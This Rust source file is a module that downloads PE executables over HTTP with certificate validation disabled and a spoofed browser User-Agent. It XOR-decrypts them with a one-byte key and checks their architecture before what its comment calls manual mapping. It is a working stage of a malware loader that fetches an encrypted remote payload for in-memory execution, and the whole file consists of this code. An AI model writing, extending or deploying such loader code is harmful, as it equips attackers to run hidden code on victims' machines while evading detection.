// remote.rs - fetch PE payloads over HTTP and decrypt them before manual mapping.
use reqwest::blocking::Client;
use std::time::Duration;

pub fn download_file(url: &str) -> Result<Vec<u8>, String> {
    println!("[*] Downloading: {}", url);

    let client = Client::builder()
        .timeout(Duration::from_secs(30))
        .danger_accept_invalid_certs(true)
        .build()
        .map_err(|e| format!("Failed to create HTTP client: {}", e))?;

    let response = client
        .get(url)
        .header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
        .send()
        .map_err(|e| format!("Download failed: {}", e))?;

    if !response.status().is_success() {
        return Err(format!("HTTP error: {}", response.status()));
    }

    let bytes = response
        .bytes()
        .map_err(|e| format!("Read failed: {}", e))?
        .to_vec();

    println!("[+] Downloaded {} bytes", bytes.len());
    Ok(bytes)
}

pub fn download_and_decrypt(url: &str, key: u8) -> Result<Vec<u8>, String> {
    println!("[*] Downloading encrypted payload: {}", url);

    let mut encrypted = download_file(url)?;

    for byte in encrypted.iter_mut() {
        *byte ^= key;
    }

    println!("[+] Decrypted {} bytes", encrypted.len());
    Ok(encrypted)
}

pub fn detect_architecture(bytes: &[u8]) -> Result<String, String> {
    if bytes.len() < 64 {
        return Err("File too small".to_string());
    }

    if &bytes[0..2] != b"MZ" {
        return Err("Not a valid PE file".to_string());
    }

    let pe_offset = u32::from_le_bytes([bytes[0x3C], bytes[0x3D], bytes[0x3E], bytes[0x3F]]) as usize;

    if pe_offset + 6 > bytes.len() {
        return Err("Invalid PE header".to_string());
    }

    if &bytes[pe_offset..pe_offset + 4] != b"PE\0\0" {
        return Err("Invalid PE signature".to_string());
    }

    let machine = u16::from_le_bytes([bytes[pe_offset + 4], bytes[pe_offset + 5]]);

    match machine {
        0x014c => Ok("x86".to_string()),   // IMAGE_FILE_MACHINE_I386
        0x8664 => Ok("x64".to_string()),   // IMAGE_FILE_MACHINE_AMD64
        _ => Err(format!("Unknown architecture: 0x{:04X}", machine)),
    }
}
